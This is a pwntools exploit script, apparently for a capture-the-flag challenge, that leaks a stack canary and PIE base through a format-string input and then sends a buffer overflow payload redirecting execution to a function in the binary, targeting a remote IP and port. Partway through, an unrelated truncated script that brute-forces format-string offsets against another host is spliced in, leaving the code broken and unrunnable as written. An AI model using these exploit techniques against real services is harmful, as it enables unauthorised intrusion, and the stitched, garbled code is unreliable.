from re import split

from pwn import *
import sys

fileName = "./pwn107-1644307530397.pwn107"
e = ELF(fileName)
context.arch = "amd64"
# i386


# libc = ELF('./libc.so.6')

# shell = asm(shellcraft.sh())
# pop_rdi = next(e.search(asm('pop rdi; ret')))
# pop_rsi = next(e.search(asm('pop rsi; ret')))
# ret = next(e.search(asm('ret')))
# context.log_level = 'DEBUG'

# e.addres = leak - e.sym.main

# printf_offset = libc.sym['printf']
# system_offset = libc.sym['system']

# rop = ROP(libc)

# pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]


if "r" in sys.argv:
    p = remote("10.112.156.178", 9007)
else:
    p = process(fileName)


if "d" in sys.argv:
    gdb.attach(
        p,
        """
        b *main
    """,
    )
    pause()


p.sendlineafter(b"streak? ", b"%13$p %19$p")
p.recvuntil(b"streak: ")
canary, pie = p.recvline().split()
print(canary, pie)
c = int(canary, 16)
pie = int(pie, 16)
print(hex(c))
print(hex(pie))


e.address = pie - 0x992
print(hex(e.address))


payload = b"a" * 24
payload += p64(c)
payload += p64(0)
payload += p64(e.sym.get_streak + 1)




loop:

rom pwn import *

HOST, PORT = '146.19.212.156', 10018  # اینارو با آدرس و پورت خودت پر کن

for n in range(1, 61):
    try:
        p = remote(HOST, PORT)
        p.recvuntil(b'username: ')
        p.sendline(f'aa %{n}$p'.encode())
        p.recvuntil(b'Hello ')
        leak = p.recvline(timeout=2).strip()
        print(f'[{n}] {leak}')
        p.close()
    except Exception as e:
        print(f'[{n}] ERROR: {e}')
        try:
            p.close()
        except:
            pass



p.sendline(payload)
p.interactive()
